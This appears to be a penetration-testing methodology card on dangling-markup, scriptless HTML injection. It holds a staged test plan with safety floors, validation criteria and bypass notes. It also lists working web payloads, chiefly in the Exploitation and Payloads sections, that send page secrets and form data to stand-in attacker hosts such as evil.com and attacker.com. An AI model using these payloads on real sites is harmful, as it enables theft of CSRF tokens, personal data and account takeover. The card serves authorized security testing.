# Dangling Markup — HTML Scriptless Injection

`pentesting-web/dangling-markup-html-scriptless-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/dangling-markup-html-scriptless-injection/README.md)

> When HTML injection is possible but JS execution is not, unterminated markup (img/meta/form/base/table/style) captures clear-text secrets, hijacks forms, or exfiltrates page content — often bypassing CSP.

## Fire when you see (fingerprints)
- HTML injection confirmed but <script>/event handlers stripped or blocked by CSP
- A secret (CSRF token, PII, reset token) rendered in clear text later in the same HTML response
- Injection point sits before an existing <form> or sensitive input in the DOM
- Strict CSP present (so classic XSS is blocked but markup-based exfil may still work)
- Same-origin HTML-injectable page distinct from the sensitive page (SS-Leaks setup)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm HTML injection lands but JS does not — inject `<b>test</b>` plus a `<script>`/`onerror` probe into a candidate sink and check CSP · *expect:* `<b>` renders but script/handler is stripped or CSP-blocked, AND a secret (CSRF token, account email, reset token) renders in clear text later in the same response (or the injection sits before an existing `<form>`/sensitive input) · *→* pass: P1 · fail: no HTML injection → stop; script executes → go to xss-cross-site-scripting instead.
- [P0.2] controlled A + B; proxy on; Collaborator ready; baseline the injectable response and note the secret's offset relative to the injection point.

**P1 · Surface mapping**
- [P1.1] HTML-injection sinks where CSP blocks script: review body, support-ticket message (rendered to staff), gift-message/order-note (rendered in Mailgun email + account view), profile/display-name, news comment.
- [P1.2] clear-text secrets co-rendered in those responses: an `authenticity_token`/CSRF value in a following `<form>`, account email, a password-reset token in a URL, the next form's hidden inputs.

**P2 · Detection probes**
- [P2.1] *do:* unterminated-attribute capture — `<img src='http://COLLAB/log?` (see Payloads); test both single- and double-quote variants · *expect:* Collaborator receives a request whose path is the HTML chunk up to the next matching quote (contains the secret) · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* tag-survival census — brute candidate danglers (`img`/`meta`/`form`/`base`/`table`/`style`) with `Auto_Wordlists/dangling_markup.txt` at low volume · *expect:* at least one tag survives sanitizer + CSP · *→* pass: P3 · fail: no dangling primitive. floor: low-volume list only — no mass spraying (no-automated-abuse).
- [P2.3] *do:* classify each surviving sink as zero-interaction (`img`/`meta`/`table`) vs click-required (`base`/`link`) · *expect:* a clean map of which exfil needs a victim click · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* deterministic capture — baseline (no payload) vs the `<img src='…?` payload · *expect:* the Collaborator path contains the exact clear-text secret present in that response; the diff proves capture (not a coincidental fetch) · *→* pass: P4.
- [P3.2] *do:* CSP-img-blocked fallback — `<meta http-equiv=refresh content='0;url=http://COLLAB?text=` (or `<style>@import//COLLAB?`; `ftp://` if Chrome drops `<`) · *expect:* same secret captured via the alternate channel · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] capture the CSRF/authenticity token of your OWN victim B via the dangling `<img>`/`<meta>` sink. *expect:* B's token arrives at Collaborator. floor: own account only; if any real third-party PII appears in a capture, stop at one redacted record.
- [P4.2] form hijack / param injection — inject `<base href='//COLLAB/'>` (redirect relative form action), or a new `<form action='//COLLAB'>` header, or a hidden `<input name=invite_user value=attacker>` before an existing form (see Payloads). *expect:* the next form submit's data goes to Collaborator, or the state-changing action is subverted. floor: prove on own account; no money-moving action executed.

**P5 · Escalation & chaining**
- [P5.1] CSP-restricted one-click exfil — `<base target='` → HTML captured into `window.name` → attacker page beacons it via `Image().src` (chain to content-security-policy-csp-bypass); or SS-Leaks 200-vs-404 via nested `<object>`/lazy-load/responsive images even under SameSite=Lax + strict CSP (Related: xs-search). Pivot: a same-origin HTML-injectable page distinct from the sensitive page.
- [P5.2] captured CSRF token → forge a state-changing request (chain to **csrf-cross-site-request-forgery**) → ATO; or form-param injection flips a privileged action. Pivot: token recovered in P4.1.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: injected payload + baseline response (secret present, not leaked) + Collaborator log showing the captured secret + the changed variable (quote style / tag) + before/after + raw req/resp + screenshot/HAR. Run the 8-gate (is JS genuinely blocked so this isn't just XSS? is the captured value actually secret? reproducible cross-session?). Severity = demonstrated ceiling (CSRF-token/PII capture→ATO = High; benign markup leak = Low/Med).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (e.g. "sanitizer strips unterminated attrs; CSP `img-src 'none'` kills img+meta channels") + evidence ref to this card's `## Live results` and engagement memory; refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator (headless browser) renders the injected unterminated markup and observes a unique-token OOB callback to the operator collector whose captured path/query contains an operator-planted SENTINEL secret placed in that same response — fired ONLY with the dangling payload and NOT the no-payload baseline (the diff proves capture, not a coincidental fetch). Precondition: `<script>`/event handlers are genuinely stripped or CSP-blocked (if JS executes it is XSS, not this card). Click-required channels (`base`/`link`) confirm after one benign operator click.
- **Success shapes:** zero-interaction — unterminated attribute `<img src='http://COLLAB?` (test single- AND double-quote), `<meta http-equiv=refresh content='0;url=…?` (CSP-img fallback; `ftp://` when Chrome drops `<`), `<style>@import//COLLAB?` (captures until `;`), `<table background='//COLLAB?'`; click-required — `<base target='`→`window.name`→`Image().src` beacon; form attacks — `<base href>` relative-action hijack, injected `<form action>`/`formaction` header, hidden `<input value="` / `<option` capture, `<form>`+hidden-input parameter injection; `<noscript>` body dump (JS disabled); SS-Leaks 200-vs-404 via nested `<object>`/lazy-load/responsive images under SameSite=Lax + strict CSP. A channel killed by CSP (`img-src 'none'`) is not a negative for the others.
- **Benign proof (floor):** operator-planted sentinel or your OWN victim B's token only; if any real third-party PII appears in a capture, stop at ONE redacted record; no money-moving form action executed; claim ATO only if a captured token is actually replayed to a state change on B.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: benign/non-secret markup leak = Low/Medium; capture of a CSRF/authenticity token or PII → forged authed request → ATO = High. The HTML-injection-but-no-JS precondition and any required victim click are recorded separately.
- **Fallback:** clean deterministic oracle (unique-token OOB callback carrying the planted sentinel + no-payload baseline diff).

**Dedup:** per-input · key = each HTML-injection sink (route-template + the reflected field) × the surviving dangling element — each sink is its own output-encoding fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject an unterminated attribute like <img src='http://COLLAB/log?  and watch collaborator for the captured HTML chunk up to the next quote
- Test both single- and double-quote variants (surrounding markup decides capture boundary)
- Confirm whether <img>/<meta>/<form>/<base>/<table>/<style> tags survive the sanitizer and CSP
- Brute-force candidate dangling elements with Auto_Wordlists/dangling_markup.txt and cure53 HTTPLeaks corpus
- Compare whether exfil requires user interaction (base/link click) vs zero-interaction (img/meta/table)


## Exploitation
- Clear-text secret theft: <img src='http://evil/log?  — browser appends HTML up to next matching quote to the URL
- CSS @import exfil: <style>@import//evil? captures code until a ';'
- <table background='//COLLAB?' captures following markup
- <base target=' captures HTML into window.name on link click (control destination page to read it)
- Form hijack: <base href='http://evil/'> redirects relative form actions; or inject new <form action='http://evil/log'> header to steal next form's data; or formaction on an injected submit button
- Clear-text secret via injected form + hidden <input value=" or <option capturing until </option>
- noscript exfil: <noscript><form action=http://evil><input submit full-screen><textarea name=contents></noscript> dumps page body when JS disabled
- Form parameter injection: inject <input type=hidden name=invite_user value=attacker> before existing form to subvert a state-changing action
- Misleading script workflow: inject duplicate id (share_with) or JS-namespace element (<img id=is_public>) to alter script control flow
- JSONP abuse: <script src='/search?q=a&call=set_sharing'> or call=alert(1) to invoke arbitrary function
- Iframe location hijack / self-iframing to leak sensitive data via iframe name attribute (CSP bypass)


## Escalation
- Chain markup capture with injected form header + hidden input to turn a passive leak into form-data theft
- CSP-restricted exfil with one click via <base target=' → window.name → Image().src beacon from attacker page
- Convert HTTP 200 vs 404 differences into attacker requests via nested <object> fallbacks / lazy-load / responsive images (SS-Leaks) even under SameSite=Lax + strict CSP


## Bypasses
- CSP bypass by exfiltrating via markup (img/meta/form/base/@import/table) instead of script
- If <img> forbidden by CSP use <meta http-equiv=refresh>
- Chrome blocks HTTP URLs containing '<' or '\n' → use ftp:// or other schemes
- http-equiv meta actions avoidable only with CSP restricting http-equiv
- <portal> requires chrome://flags/#enable-portals enabled


## Payloads
```
<img src='http://attacker.com/log.php?HTML=
<meta http-equiv="refresh" content='0; url=http://evil.com/log.php?text=
<meta http-equiv="refresh" content='0;URL=ftp://evil.com?a=
<style>@import//hackvertor.co.uk?
<table background='//COLLAB.burpcollaborator.net?'
<base target='  …steal me'<b>test</b>
<base href="http://evil.com/" />
<button name=xss type=submit formaction="https://evil">
<input type='hidden' name='review_body' value="
<noscript><form action=http://evil><input type=submit style=position:absolute;left:0;top:0;width:100%;height:100%><textarea name=contents></noscript>
<a href=http://attacker.net/payload.html>click</a><base target='
<meta http-equiv="Set-Cookie" Content="SESSID=1">
<portal src='https://attacker-server?
```


## Tools
- Burp Collaborator
- Auto_Wordlists/dangling_markup.txt
- cure53 HTTPLeaks test corpus (leak.html)


## Notes
- Not direct XSS — a scriptless technique for when JS execution is blocked
- SS-Leaks = HTML-injectable same-origin page used to attack a different sensitive page
- Some HTTPLeaks elements are not dangling-markup but still leak connectivity


## Related
- pentesting-web/xss-cross-site-scripting/
- pentesting-web/content-security-policy-csp-bypass/
- pentesting-web/content-spoofing-text-injection.md
- pentesting-web/xs-search/ (CSS injection, lazy-load images)

